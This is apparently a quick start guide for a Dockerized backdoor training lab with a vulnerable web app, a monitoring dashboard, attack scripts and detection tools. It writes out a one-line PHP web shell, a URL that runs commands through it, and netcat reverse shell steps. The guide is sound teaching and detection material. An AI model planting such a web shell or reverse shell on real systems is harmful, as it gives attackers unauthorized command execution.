# Quick Start Guide

## Prerequisites

- Docker installed
- Docker Compose installed
- At least 4GB of available RAM
- 10GB of available disk space

## Installation

### 1. Clone or Navigate to Demo Directory

```bash
cd backdoor-demo
```

### 2. Verify Dependencies

```bash
make install-deps
```

### 3. Build and Start Demo

```bash
make up
```

Or manually:

```bash
docker-compose up -d
```

## Access Points

Once the demo is running, you can access:

### Vulnerable Web Application
```
http://localhost:8080
```

**Features:**
- File upload vulnerability
- Hidden backdoor files
- Weak authentication
- Multiple attack surfaces

### Monitoring Dashboard
```
http://localhost:9090
```

**Features:**
- Real-time network monitoring
- Suspicious activity alerts
- HTTP request logging
- Security event tracking

### Attacker Console

```bash
make attack-menu
```

Or manually:

```bash
docker exec -it backdoor-attacker /attacks/menu.sh
```

## Demo Workflow

### Step 1: Explore the Vulnerable Application

1. Visit http://localhost:8080
2. Try uploading files
3. Explore the application structure
4. Look for hidden files

### Step 2: Launch Attacks

```bash
make attack-menu
```

**Available Attacks:**
1. Web Shell Exploitation
2. Reverse Shell Attack
3. File Upload Bypass
4. Admin Panel Bruteforce
5. Persistence Mechanisms
6. Data Exfiltration
7. Privilege Escalation

### Step 3: Monitor Activity

Visit http://localhost:9090 to see:
- Network connections
- Suspicious activities
- HTTP requests
- Security alerts

### Step 4: Detect Backdoors

```bash
make detect
```

This runs:
- Web shell scanner
- Network analysis
- Persistence checker
- Integrity verification

## Common Commands

### View Logs
```bash
make logs              # All logs
make logs-victim       # Victim logs only
make logs-attacker     # Attacker logs only
make logs-monitor      # Monitoring logs only
```

### Access Shells
```bash
make attack-shell      # Attacker bash shell
make victim-shell      # Victim bash shell
```

### Container Management
```bash
make status            # Show container status
make restart           # Restart all containers
make down              # Stop all containers
make clean             # Remove everything
```

## Example Attack Scenario

### Scenario 1: Web Shell Exploitation

1. Start the attacker console:
   ```bash
   make attack-menu
   ```

2. Select option `1` (Web Shell Exploitation)

3. The script will:
   - Test backdoor availability
   - Execute system commands
   - Enumerate the system
   - Provide interactive shell

4. Monitor the attack:
   - Open http://localhost:9090
   - Watch network connections
   - See suspicious activities

5. Detect the backdoor:
   ```bash
   make detect
   ```

### Scenario 2: Reverse Shell Attack

1. Access attacker console:
   ```bash
   docker exec -it backdoor-attacker /bin/bash
   cd /attacks
   ```

2. Start a listener:
   ```bash
   nc -lvp 4444 &
   ```

3. Trigger reverse shell:
   ```bash
   ./exploits/02_reverse_shell.sh
   ```

4. Check monitoring dashboard for:
   - Outbound connections
   - Suspicious process spawning
   - Network anomalies

### Scenario 3: File Upload Attack

1. Visit http://localhost:8080

2. Upload a PHP web shell:
   - Create a file `shell.php`:
     ```php
     <?php system($_GET['cmd']); ?>
     ```
   - Upload through the web interface

3. Access the uploaded shell:
   ```
   http://localhost:8080/uploads/shell.php?cmd=whoami
   ```

4. Run detection:
   ```bash
   make detect
   ```

## Troubleshooting

### Containers won't start

```bash
# Check Docker is running
docker ps

# Check logs for errors
make logs

# Clean and rebuild
make clean
make build
make up
```

### Can't access web interfaces

```bash
# Check if ports are already in use
lsof -i :8080
lsof -i :9090

# Change ports in docker-compose.yml if needed
```

### Permission denied errors

```bash
# Make scripts executable
chmod +x detection/*.sh
chmod +x attacker-tools/exploits/*.sh
chmod +x attacker-tools/menu.sh
```

### Network connectivity issues

```bash
# Check network
docker network ls
docker network inspect backdoor-demo_backdoor-net

# Recreate network
make down
make up
```

## Security Warning

⚠️ **IMPORTANT**: This demo environment contains real vulnerabilities and should ONLY be run in isolated environments. Do not expose these containers to the internet or untrusted networks.

**Safety Measures in Place:**
- Isolated Docker network
- No external network access by default
- Clear warnings and educational focus
- Easy cleanup with `make clean`

## Learning Resources

After completing the demo, read:
- `SECURITY_GUIDE.md` - Detailed security analysis
- `README.md` - Complete documentation
- Detection scripts - Learn how to find backdoors
- Attack scripts - Understand attack techniques

## Next Steps

1. Try all attack scenarios
2. Practice detection techniques
3. Study the attack code
4. Modify and experiment
5. Apply knowledge to secure real systems

## Support

For issues or questions:
1. Check the logs: `make logs`
2. Review documentation: `README.md`
3. Ensure Docker is running properly

## Clean Up

When finished:

```bash
make clean
```

This removes all containers, volumes, and images.

---

**Remember: Use this knowledge ethically and only for authorized security testing.**

